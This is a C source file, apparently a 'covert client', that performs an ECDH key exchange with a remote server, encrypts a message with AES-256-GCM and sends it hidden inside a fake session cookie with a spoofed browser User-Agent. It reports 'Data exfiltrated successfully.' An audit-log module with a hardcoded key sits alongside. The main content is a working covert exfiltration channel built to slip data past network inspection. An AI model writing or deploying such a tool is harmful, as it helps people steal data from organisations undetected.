#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>
#include <openssl/evp.h>
#include <openssl/rand.h>
#include <openssl/bio.h>
#include <openssl/buffer.h>
#include <openssl/sha.h>
#include <openssl/pem.h>
#include <curl/curl.h>

#define AES_KEY_LEN 32
#define AES_IV_LEN 12
#define AES_TAG_LEN 16
#define LOG_FILE "admin_audit.log.enc"

//Compile:
//gcc covert_client_v3.c -o covert_client -lssl -lcrypto -lcurl
//Run:
//./covert_client https://your-server.com/handshake https://your-server.com/data "TopSecretMessage"


typedef struct {
    unsigned char ciphertext[1024];
    unsigned char iv[AES_IV_LEN];
    unsigned char tag[AES_TAG_LEN];
    int ciphertext_len;
} EncryptedPayload;

// Binary record written to the audit log. Byte-for-byte identical to the
// LogEntry struct in audit_decryptor.c so the decryptor can read it back.
typedef struct {
    unsigned char ciphertext[512];
    unsigned char iv[AES_IV_LEN];
    unsigned char tag[AES_TAG_LEN];
    int ciphertext_len;
} AuditLogEntry;

// Shared secret for the audit log. MUST match admin_key in audit_decryptor.c.
// Exactly 32 bytes for AES-256.
#define ADMIN_AUDIT_KEY "ADMIN_AUDIT_KEY_0123456789012345"

// Structure to capture server response during handshake
struct MemoryStruct {
    char *memory;
    size_t size;
};

// --- MODULE 1: ECDH KEY EXCHANGE ---

// Callback for CURL to write the server's public key into memory
static size_t WriteMemoryCallback(void *contents, size_t size, size_t nmemb, void *userp) {
    size_t realsize = size * nmemb;
    struct MemoryStruct *mem = (struct MemoryStruct *)userp;
    char *ptr = realloc(mem->memory, mem->size + realsize + 1);
    if (!ptr) return 0;
    mem->memory = ptr;
    memcpy(&(mem->memory[mem->size]), contents, realsize);
    mem->size += realsize;
    mem->memory[mem->size] = 0;
    return realsize;
}

// Generates EC Keypair and returns the Public Key in PEM format
EVP_PKEY* generate_ec_keypair(char **pub_key_pem_out) {
    EVP_PKEY_CTX *ctx = EVP_PKEY_CTX_new_id(EVP_PKEY_EC, NULL);
    EVP_PKEY *pkey = NULL;
    EVP_PKEY_keygen_init(ctx);
    EVP_PKEY_CTX_set_ec_paramgen_curve_nid(ctx, NID_X9_62_prime256v1);
    EVP_PKEY_keygen(ctx, &pkey);

    // Convert Public Key to PEM string to send over HTTP
    BIO *bio = BIO_new(BIO_s_mem());
    PEM_write_bio_PUBKEY(bio, pkey);
    char *pub_str;
    long pub_len = BIO_get_mem_data(bio, &pub_str);
    *pub_key_pem_out = strndup(pub_str, pub_len);
    BIO_free(bio);

    EVP_PKEY_CTX_free(ctx);
    return pkey;
}

// Derives the shared AES key from local private and remote public key
int derive_shared_secret(EVP_PKEY *my_priv, EVP_PKEY *peer_pub, unsigned char *secret) {
    EVP_PKEY_CTX *ctx = EVP_PKEY_CTX_new(my_priv, NULL);
    if (!ctx || EVP_PKEY_derive_init(ctx) <= 0 || EVP_PKEY_derive_set_peer(ctx, peer_pub) <= 0) return -1;
    
    size_t secret_len = AES_KEY_LEN;
    if (EVP_PKEY_derive(ctx, secret, &secret_len) <= 0) return -1;
    
    EVP_PKEY_CTX_free(ctx);
    return 0;
}

// --- MODULE 2: ENCRYPTION & OBFUSCATION ---

int encrypt_payload(unsigned char *plaintext, int plaintext_len, unsigned char *key, EncryptedPayload *out) {
    EVP_CIPHER_CTX *ctx = EVP_CIPHER_CTX_new();
    int len;
    RAND_bytes(out->iv, AES_IV_LEN);
    EVP_EncryptInit_ex(ctx, EVP_aes_256_gcm(), NULL, key, out->iv);
    EVP_EncryptUpdate(ctx, out->ciphertext, &len, plaintext, plaintext_len);
    out->ciphertext_len = len;
    EVP_EncryptFinal_ex(ctx, out->ciphertext + len, &len);
    out->ciphertext_len += len;
    EVP_CIPHER_CTX_ctrl(ctx, EVP_CTRL_GCM_GET_TAG, AES_TAG_LEN, out->tag);
    EVP_CIPHER_CTX_free(ctx);
    return 0;
}

char* base64_encode(const unsigned char* buffer, size_t length) {
    BIO *bio, *b64;
    BUF_MEM *bufferPtr;
    b64 = BIO_new(BIO_f_base64());
    bio = BIO_new(BIO_s_mem());
    bio = BIO_push(b64, bio);
    BIO_set_flags(bio, BIO_FLAGS_BASE64_NO_NL);
    BIO_write(bio, buffer, length);
    BIO_flush(bio);
    BIO_get_mem_ptr(bio, &bufferPtr);
    char* res = strndup(bufferPtr->data, bufferPtr->length);
    BIO_free_all(bio);
    return res;
}

// --- MODULE 3: ACCOUNTABILITY ---

// Writes an AES-256-GCM encrypted audit record. The log line (timestamp,
// status, destination, payload hash) is the plaintext; only an admin with the
// audit key can read it, and the GCM tag makes tampering detectable.
// Every attempt is logged, successful or not, so the admin sees invalid /
// failed events as well as valid ones.
void log_event_securely(const char *status, const char *url, const char *hash) {
    time_t now = time(NULL);
    char *ts = ctime(&now);
    ts[strlen(ts) - 1] = '\0';

    char line[512];
    int line_len = snprintf(line, sizeof(line),
                            "[%s] STATUS: %s | DEST: %s | HASH: %s\n",
                            ts, status, url, hash);

    unsigned char admin_key[AES_KEY_LEN] = ADMIN_AUDIT_KEY;
    AuditLogEntry entry;
    memset(&entry, 0, sizeof(entry));
    RAND_bytes(entry.iv, AES_IV_LEN);

    EVP_CIPHER_CTX *ctx = EVP_CIPHER_CTX_new();
    int len;
    EVP_EncryptInit_ex(ctx, EVP_aes_256_gcm(), NULL, admin_key, entry.iv);
    EVP_EncryptUpdate(ctx, entry.ciphertext, &len, (unsigned char *)line, line_len);
    entry.ciphertext_len = len;
    EVP_EncryptFinal_ex(ctx, entry.ciphertext + len, &len);
    entry.ciphertext_len += len;
    EVP_CIPHER_CTX_ctrl(ctx, EVP_CTRL_GCM_GET_TAG, AES_TAG_LEN, entry.tag);
    EVP_CIPHER_CTX_free(ctx);

    FILE *fp = fopen(LOG_FILE, "ab");
    if (fp) {
        fwrite(&entry, sizeof(entry), 1, fp);
        fclose(fp);
    }
}

// --- MODULE 4: TRANSPORT ---

int perform_handshake(const char *url, const char *client_pub_pem, char **server_pub_pem_out) {
    CURL *curl;
    struct MemoryStruct chunk = {malloc(1), 0};
    int success = -1;

    curl = curl_easy_init();
    if (curl) {
        struct curl_slist *headers = NULL;
        headers = curl_slist_append(headers, "Content-Type: text/plain");
        
        curl_easy_setopt(curl, CURLOPT_URL, url);
        curl_easy_setopt(curl, CURLOPT_POSTFIELDS, client_pub_pem);
        curl_easy_setopt(curl, CURLOPT_HTTPHEADER, headers);
        curl_easy_setopt(curl, CURLOPT_WRITEFUNCTION, WriteMemoryCallback);
        curl_easy_setopt(curl, CURLOPT_WRITEDATA, (void *)&chunk);

        if (curl_easy_perform(curl) == CURLE_OK) {
            *server_pub_pem_out = strdup(chunk.memory);
            success = 0;
        }
        curl_slist_free_all(headers);
        curl_easy_cleanup(curl);
    }
    free(chunk.memory);
    return success;
}

int transmit_data(const char *url, const char *encoded_payload) {
    CURL *curl = curl_easy_init();
    if (!curl) return -1;

    char cookie[2048];
    snprintf(cookie, sizeof(cookie), "Cookie: session_id=%s", encoded_payload);
    struct curl_slist *headers = NULL;
    headers = curl_slist_append(headers, cookie);
    headers = curl_slist_append(headers, "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)");

    curl_easy_setopt(curl, CURLOPT_URL, url);
    curl_easy_setopt(curl, CURLOPT_HTTPHEADER, headers);
    curl_easy_setopt(curl, CURLOPT_USE_SSL, CURLUSESSL_ALL);

    CURLcode res = curl_easy_perform(curl);
    curl_slist_free_all(headers);
    curl_easy_cleanup(curl);
    return (res == CURLE_OK) ? 0 : -1;
}

// --- MAIN EXECUTION FLOW ---

int main(int argc, char *argv[]) {
    if (argc < 3) {
        printf("Usage: %s <handshake_url> <data_url> <message>\n", argv[0]);
        return 1;
    }

    const char *handshake_url = argv[1];
    const char *data_url = argv[2];
    const char *message = argv[3];

    printf("[*] Initializing Secure Key Exchange (ECDH)...\n");

    // Compute the payload hash up front so every audit record (including
    // failures that abort before transmission) can reference it.
    unsigned char hash[SHA256_DIGEST_LENGTH];
    SHA256((unsigned char*)message, strlen(message), hash);
    char hash_str[65];
    for(int i=0; i<32; i++) sprintf(hash_str+(i*2), "%02x", hash[i]);

    // 1. Generate Client Keypair
    char *client_pub_pem = NULL;
    EVP_PKEY *client_priv = generate_ec_keypair(&client_pub_pem);

    // 2. Handshake: Send Client Public, Get Server Public
    char *server_pub_pem = NULL;
    if (perform_handshake(handshake_url, client_pub_pem, &server_pub_pem) != 0) {
        fprintf(stderr, "[!] Handshake Failed. Check connectivity/URL.\n");
        log_event_securely("HANDSHAKE_FAILED", handshake_url, hash_str);
        free(client_pub_pem);
        EVP_PKEY_free(client_priv);
        return 1;
    }
    printf("[+] Handshake complete. Shared secret established.\n");

    // 3. Convert Server PEM back to EVP_PKEY
    BIO *bio = BIO_new_mem_buf(server_pub_pem, -1);
    EVP_PKEY *server_pub = PEM_read_bio_PUBKEY(bio, NULL, NULL, NULL);
    BIO_free(bio);

    // 4. Derive Shared Secret
    unsigned char shared_key[AES_KEY_LEN];
    derive_shared_secret(client_priv, server_pub, shared_key);

    // 5. Encrypt and Encode
    // Pack [IV][TAG][CIPHERTEXT] into one buffer so the receiver has everything
    // it needs to decrypt, then Base64-encode the whole thing.
    EncryptedPayload payload;
    encrypt_payload((unsigned char*)message, strlen(message), shared_key, &payload);

    unsigned char packed[AES_IV_LEN + AES_TAG_LEN + 1024];
    memcpy(packed, payload.iv, AES_IV_LEN);
    memcpy(packed + AES_IV_LEN, payload.tag, AES_TAG_LEN);
    memcpy(packed + AES_IV_LEN + AES_TAG_LEN, payload.ciphertext, payload.ciphertext_len);
    int packed_len = AES_IV_LEN + AES_TAG_LEN + payload.ciphertext_len;
    char *encoded = base64_encode(packed, packed_len);

    // 6. Transmit  (7. Audit every outcome, valid or not)
    if (transmit_data(data_url, encoded) == 0) {
        log_event_securely("SUCCESS", data_url, hash_str);
        printf("[+] Data exfiltrated successfully.\n");
    } else {
        log_event_securely("TRANSMIT_FAILED", data_url, hash_str);
        printf("[!] Transmission failed.\n");
    }

    // Cleanup
    free(client_pub_pem);
    free(server_pub_pem);
    free(encoded);
    EVP_PKEY_free(client_priv);
    EVP_PKEY_free(server_pub);

    return 0;
}